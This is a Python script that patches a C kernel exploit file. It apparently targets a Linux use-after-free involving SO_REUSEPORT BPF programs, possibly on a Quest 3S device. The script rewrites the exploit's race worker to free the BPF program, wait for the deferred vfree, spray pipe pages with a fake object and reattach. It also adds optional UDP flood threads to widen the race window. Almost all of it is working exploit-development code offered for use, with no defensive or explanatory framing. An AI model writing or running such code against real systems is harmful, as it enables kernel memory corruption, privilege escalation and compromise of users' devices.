import re, pathlib

p = pathlib.Path("exploit/kn_52910_quest3s.c")
s = p.read_text()
if not p.with_suffix(".c.bak").exists():
    p.with_suffix(".c.bak").write_text(s)

# constants
s = re.sub(r'#define KN_PIPES\s+\d+', '#define KN_PIPES    512', s)
s = re.sub(r'#define KN_DUP\s+\d+', '#define KN_DUP      256', s)
s = re.sub(r'#define KN_EPOLL\s+\d+', '#define KN_EPOLL    256', s)

new_worker = r'''
static volatile int kn_flood_stop;

static void *kn_flood_worker(void *arg)
{
    int fd = (int)(long)arg;
    unsigned char p[KN_PKT];

    memset(p, 0, sizeof(p));
    while (!kn_flood_stop)
        (void)send(fd, p, sizeof(p), MSG_DONTWAIT | MSG_NOSIGNAL);
    return NULL;
}

static void *kn_worker(void *arg)
{
    int alt = 0;
    unsigned long round = 0;

    (void)arg;
    pin(1);
    setpriority(PRIO_PROCESS, 0, 19);
    for (;;) {
        struct kn_fprog *r;
        unsigned cursor = 0;

        pthread_barrier_wait(&kn_bar);
        if (atomic_load(&kn_stop))
            break;
        round++;
        atomic_store(&kn_epoch, round);
        kn_busy(kn_worker_delay);

        r = alt ? &kn_pa : &kn_pb;
        alt = !alt;

#ifdef KN_QEMU_TEST
        unsigned long long tw0 = kn_now_ns(), tw1 = 0;
        {
            int zero = 0;

            (void)r;
            if (setsockopt(kn_socks[0], SOL_SOCKET, 68 /*SO_DETACH_REUSEPORT_BPF*/,
                           &zero, sizeof(zero))) {
                logf("[-] REUSEPORT detach failed errno=%d\n", errno);
                atomic_store(&kn_stop, 1);
                break;
            }
        }
        usleep(2000);
        while (cursor < KN_PIPES) {
            sched_yield();
            for (int b = 0; b < KN_BATCH && cursor < KN_PIPES; b++, cursor++) {
                if (write(kn_pipes[cursor][1], kn_fake, PAGE) != (ssize_t)PAGE)
                    break;
            }
        }
        tw1 = kn_now_ns();
#else
        {
            int zero = 0;

            /* YOLKFULL ORDER: free -> yield for deferred vfree -> spray -> yield -> reattach */
            if (setsockopt(kn_socks[0], SOL_SOCKET, 68 /*SO_DETACH_REUSEPORT_BPF*/,
                           &zero, sizeof(zero))) {
                logf("[-] REUSEPORT detach failed errno=%d\n", errno);
                atomic_store(&kn_stop, 1);
                break;
            }

            /* yield CPU so bpf_prog_free_deferred (vfree) can run */
            usleep(2000);

            while (cursor < KN_PIPES) {
                sched_yield();
                for (int b = 0; b < KN_BATCH && cursor < KN_PIPES; b++, cursor++) {
                    if (write(kn_pipes[cursor][1], kn_fake, PAGE) != (ssize_t)PAGE)
                        break;
                }
            }

            /* give the stalled reader time to hit the reclaimed page */
            usleep(2000);

            if (setsockopt(kn_socks[0], SOL_SOCKET, KN_SOL_CBPF, r, sizeof(*r))) {
                logf("[-] REUSEPORT reattach failed errno=%d\n", errno);
                atomic_store(&kn_stop, 1);
                break;
            }
        }
#endif

        pthread_barrier_wait(&kn_bar);
        for (int i = 0; i < KN_PIPES; i++) {
            close(kn_pipes[i][0]);
            close(kn_pipes[i][1]);
            if (pipe(kn_pipes[i])) {
                kn_pipes[i][0] = kn_pipes[i][1] = -1;
            }
        }
#ifdef KN_QEMU_TEST
        if (round <= 200)
            logf("[diag] worker round=%lu so_ns=%llu spray_ns=%llu\n",
                 round, tw1 - tw0, kn_now_ns() - tw1);
#endif
        pthread_barrier_wait(&kn_bar);
    }
    return NULL;
}

'''

a = s.index("static void *kn_worker(void *arg)")
b = s.index("static int kn_main(", a)
s = s[:a] + new_worker + s[b:]

# remove previous flood blocks if rerun
s = re.sub(r'\n    pthread_t kn_floods\[4\];.*?\n    \}\n', '\n', s, count=1, flags=re.S)
s = re.sub(r'\n    kn_flood_stop = 1;.*?\n    \}\n', '\n', s, count=1, flags=re.S)

spawn_old = '''    pthread_barrier_init(&kn_bar, NULL, 2);
    if (pthread_create(&worker, NULL, kn_worker, NULL)) {
        logf("[-] worker thread failed\\n");
        return 1;
    }
'''
spawn_new = spawn_old + '''
    pthread_t kn_floods[4];
    int kn_flood_fds[4];
    int kn_nfloods = getenv("KN_FLOOD") ? 4 : 0;
    for (int i = 0; i < kn_nfloods; i++) {
        kn_flood_fds[i] = socket(AF_INET, SOCK_DGRAM | SOCK_NONBLOCK, 0);
        if (kn_flood_fds[i] >= 0)
            connect(kn_flood_fds[i], (struct sockaddr *)&dst, sizeof(dst));
        pthread_create(&kn_floods[i], NULL, kn_flood_worker, (void *)(long)kn_flood_fds[i]);
    }
'''
if spawn_old in s:
    s = s.replace(spawn_old, spawn_new, 1)

end_old = '''    pthread_barrier_wait(&kn_bar);
    logf("[-] no UAF hit after %lu iterations\\n", iter);
    return 1;
}'''
end_new = '''    kn_flood_stop = 1;
    for (int i = 0; i < kn_nfloods; i++) {
        pthread_join(kn_floods[i], NULL);
        if (kn_flood_fds[i] >= 0)
            close(kn_flood_fds[i]);
    }
    pthread_barrier_wait(&kn_bar);
    logf("[-] no UAF hit after %lu iterations\\n", iter);
    return 1;
}'''
if end_old in s:
    s = s.replace(end_old, end_new, 1)

p.write_text(s)
print("patched ok")
